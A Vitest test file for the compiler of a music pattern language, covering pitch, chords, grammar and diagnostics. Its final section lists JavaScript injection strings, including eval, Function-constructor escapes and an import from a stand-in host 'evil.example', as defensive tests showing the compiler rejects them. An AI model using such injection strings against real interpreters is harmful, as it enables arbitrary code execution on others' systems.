import { describe, expect, it } from 'vitest'
import { Note } from 'tonal'
import { compile } from '../../src/language/compile'
import { noteToMidi } from '../../src/language/pitch'
import { CHORD_TABLE, parseChord, voiceChord } from '../../src/language/chords'
import { lineCol } from '../../src/language/position'
import { diagsOf, mustCompile } from './helpers'
import { readFileSync } from 'node:fs'
import { resolve } from 'node:path'

const example = (n: string) => readFileSync(resolve(__dirname, '../../examples', n), 'utf8')

describe('pitch', () => {
  it('MIDI = 12 × (octave+1) + pc + acc, khớp Tonal', () => {
    for (const n of ['c4', 'C4', 'c#4', 'db4', 'a4', 'b3', 'cb4', 'b#3', 'c-1', 'g9', 'a1', 'e5']) {
      expect(noteToMidi(n), n).toBe(Note.midi(n.toUpperCase().replace(/^([A-G])B/, '$1b')))
    }
    expect(noteToMidi('c4')).toBe(60)
    expect(noteToMidi('c#4')).toBe(61)
    expect(noteToMidi('a4')).toBe(69)
    expect(noteToMidi('c-1')).toBe(0)
    expect(noteToMidi('g9')).toBe(127)
  })
  it('từ chối ngoài 0…127', () => {
    expect(noteToMidi('g#9')).toBeNull()
    expect(noteToMidi('cb-1')).toBeNull()
    expect(noteToMidi('c10')).toBeNull()
  })
})

describe('chords', () => {
  it('bảng hậu tố bắt buộc', () => {
    expect(CHORD_TABLE['']).toEqual([0, 4, 7])
    expect(CHORD_TABLE['^7']).toEqual([0, 4, 7, 11])
    expect(CHORD_TABLE['13']).toEqual([0, 4, 7, 10, 14, 21])
    expect(CHORD_TABLE['sus']).toEqual(CHORD_TABLE['sus4'])
  })
  it('voicing v1: root 48…59', () => {
    const v = (n: string) => {
      const p = parseChord(n)!
      return voiceChord(p.rootPc, p.intervals)
    }
    expect(v('C^7')).toEqual([48, 52, 55, 59])
    expect(v('Baug')).toEqual([59, 63, 67])
    expect(v('Em9')).toEqual([52, 55, 59, 62, 66])
    expect(v('Cb')).toEqual([59, 63, 66])
    expect(v('A#')).toEqual([58, 62, 65])
  })
  it('A#o không thuộc tập hỗ trợ, không tự sửa thành trưởng', () => {
    const d = diagsOf('x = chord("A#o")')
    expect(d[0].code).toBe('E02')
    expect(d[0].message).toContain('A#o')
  })
  it('A#@3 là A thăng trưởng trọng số 3', () => {
    const p = mustCompile('x = chord("[A#@3 C]")')
    const seq = p.tracks[0].pattern
    if (seq.type !== 'seq') throw new Error()
    const inner = seq.items[0].node
    if (inner.type !== 'seq') throw new Error()
    expect(inner.items[0].weight).toBe(3)
  })
})

describe('grammar', () => {
  it('tài liệu rỗng hợp lệ và im lặng', () => {
    const r = compile('', 1)
    expect(r.program?.tracks).toEqual([])
    expect(compile('# chỉ comment\n\n', 1).program?.tracks).toEqual([])
  })
  it('first.loop và studio.loop biên dịch được', () => {
    expect(mustCompile(example('first.loop')).tracks.map((t) => t.name)).toEqual(['bells', 'piano', 'drums'])
    expect(mustCompile(example('studio.loop')).tracks.map((t) => t.name)).toEqual([
      'bells', 'piano', 'drums', 'bass', 'synth', 'chop', 'lead', 'bells_hook', 'strum',
    ])
  })
  it('chuỗi ba nháy đa dòng, offset giữ nguyên', () => {
    const src = 'a = note("""c4\n  d4""")'
    const p = mustCompile(src)
    const pat = p.tracks[0].pattern
    if (pat.type !== 'seq') throw new Error()
    const d4 = pat.items[1].node
    expect(d4.type === 'atom' && src.slice(d4.span.from, d4.span.to)).toBe('d4')
  })
  it('xuống dòng trong ngoặc hàm, whitespace quanh toán tử', () => {
    const p = mustCompile('strum   =   chord("C").voicing().struct(\n  "x ~")\n')
    expect(p.tracks[0].struct).not.toBeNull()
  })
  it('dòng/cột hiển thị từ 1', () => {
    expect(lineCol('ab\ncd', 4)).toEqual({ line: 2, col: 2 })
  })
  it('method không phụ thuộc thứ tự chain', () => {
    const a = mustCompile('p = chord("C").gain(0.5).voicing().pan(-0.5)').tracks[0]
    const b = mustCompile('p = chord("C").pan(-0.5).voicing().gain(0.5)').tracks[0]
    expect([a.gain, a.pan, a.voicing]).toEqual([b.gain, b.pan, b.voicing])
  })
  it('spiral() và spiral(place="behind") cùng mặc định', () => {
    expect(mustCompile('p = chord("C").spiral()').tracks[0].spiral).toEqual({ place: 'behind' })
    expect(mustCompile('p = chord("C").spiral(place="behind")').tracks[0].spiral).toEqual({ place: 'behind' })
  })
  it('sound ghi đè preset', () => {
    expect(mustCompile('x = note("c4").sound("bell")').tracks[0].sound).toBe('bell')
  })
})

describe('diagnostics §5.3', () => {
  it('E01 thiếu dấu đóng, chỉ đúng dòng/cột nhóm mở', () => {
    const src = 'a = note("c4")\nb = note("c4")\nc = note("c4 [d4 e4")'
    const d = diagsOf(src)
    expect(d[0].code).toBe('E01')
    expect(d[0].message).toBe('Thiếu ] cho nhóm mở ở dòng 3, cột 14')
    expect(src.slice(d[0].span.from, d[0].span.to)).toBe('[')
  })
  it('E02 token sai loại có gợi ý', () => {
    const d = diagsOf('a = note("h4")')
    expect(d[0].code).toBe('E02')
    expect(d[0].message).toBe('h4 không phải nốt')
    expect(d[0].hint).toBe('Thử g4 hoặc a4')
  })
  it('E02 trống lạ', () => {
    expect(diagsOf('a = s("bd kk")')[0].code).toBe('E02')
  })
  it('E03 trùng track', () => {
    const d = diagsOf('x = note("c4")\nbass = note("c2")\nbass = note("d2")')
    expect(d[0].code).toBe('E03')
    expect(d[0].message).toBe('bass đã được khai báo ở dòng 2')
  })
  it('E04 method không hợp lệ', () => {
    expect(diagsOf('a = note("c4").struct("x")')[0].code).toBe('E04')
    expect(diagsOf('a = note("c4").voicing()')[0].code).toBe('E04')
    expect(diagsOf('a = chord("C").voicing().voicing()')[0].code).toBe('E04')
    expect(diagsOf('a = note("c4").gain(3)')[0].code).toBe('E04')
    expect(diagsOf('a = note("c4").fast(2)')[0].code).toBe('E04')
    expect(diagsOf('a = chord("C").struct("x y")')[0].code).toBe('E02')
  })
  it('E05 vượt giới hạn lần đánh', () => {
    const d = diagsOf('a = s("[hh*32]*32")')
    expect(d[0].code).toBe('E05')
    expect(d[0].message).toContain('Pattern vượt 512 lần đánh mỗi ô')
  })
  it('E05 toàn bài vượt 2048 onset', () => {
    const lines = Array.from({ length: 5 }, (_, i) => `t${i} = s("[hh*32]*15")`).join('\n')
    expect(diagsOf(lines).some((d) => d.code === 'E05')).toBe(true)
  })
  it('E05 quá 32 track', () => {
    const lines = Array.from({ length: 33 }, (_, i) => `t${i} = s("bd")`).join('\n')
    expect(diagsOf(lines)[0].code).toBe('E05')
  })
  it('E05 @ và * vượt khoảng', () => {
    expect(diagsOf('a = note("c4@65")')[0].code).toBe('E05')
    expect(diagsOf('a = note("c4*33")')[0].code).toBe('E05')
    expect(mustCompile('a = note("c4@64 d4*32")').tracks).toHaveLength(1)
  })
  it('E05 quá 64 KiB', () => {
    const big = '# ' + 'x'.repeat(64 * 1024) + '\n'
    expect(diagsOf(big)[0].code).toBe('E05')
  })
  it('cấm @ trực tiếp trong < >, cho phép * và @ trong [ ] lồng', () => {
    expect(diagsOf('a = note("<c4@2 d4>")')[0].code).toBe('E02')
    expect(mustCompile('a = note("<c4*2 [d4@3 e4]>")').tracks).toHaveLength(1)
  })
  it('không ghép * và @ trên cùng atom, cấm nhóm rỗng', () => {
    expect(diagsOf('a = note("c4@2*2")')[0].message).toContain('Không ghép')
    expect(diagsOf('a = note("[]")')[0].message).toBe('Nhóm rỗng')
    expect(diagsOf('a = note("<>")')[0].message).toBe('Nhóm rỗng')
  })
  it('chuỗi một dòng không được xuống dòng', () => {
    expect(diagsOf('a = note("c4\nd4")')[0].code).toBe('E01')
  })
})

describe('T15 — đầu vào nguy hiểm', () => {
  it('nhóm sâu 9 bị từ chối có vị trí, sâu 8 được', () => {
    const deep = (n: number) => `a = note("${'['.repeat(n)}c4${']'.repeat(n)}")`
    expect(mustCompile(deep(8)).tracks).toHaveLength(1)
    const d = diagsOf(deep(9))
    expect(d[0].code).toBe('E05')
    expect(d[0].span.from).toBe(10 + 8)
  })
  it('nhóm sâu cực lớn không tràn stack', () => {
    const src = `a = note("${'['.repeat(100000)}c4${']'.repeat(100000)}")`
    expect(diagsOf(src)[0].code).toBe('E05')
  })
  it('*0 bị từ chối', () => {
    const d = diagsOf('a = note("c4*0")')
    expect(d[0].code).toBe('E02')
    expect(d[0].span).toEqual({ from: 12, to: 14 })
  })
  it('tên trùng bị từ chối', () => {
    expect(diagsOf('a = note("c4")\na = note("d4")')[0].code).toBe('E03')
  })
  it('mã JS tùy ý không được thực thi', () => {
    const g = globalThis as Record<string, unknown>
    g.__pwned = false
    const attacks = [
      'globalThis.__pwned = true',
      'a = note("c4"); globalThis.__pwned = true',
      'a = eval("globalThis.__pwned = true")',
      'a = note(`${globalThis.__pwned = true}`)',
      'import x from "https://evil.example/x.js"',
      'a = note("c4").constructor("globalThis.__pwned=true")()',
      'a = new Function("globalThis.__pwned=true")',
      '__proto__ = note("c4")\nconstructor = note("d4")',
    ]
    for (const src of attacks) {
      const r = compile(src, 1)
      if (src.startsWith('__proto__')) {
        expect(r.program?.tracks.map((t) => t.name)).toEqual(['__proto__', 'constructor'])
      } else {
        expect(r.program, src).toBeNull()
        expect(r.diagnostics.length).toBeGreaterThan(0)
      }
    }
    expect(g.__pwned).toBe(false)
  })
})
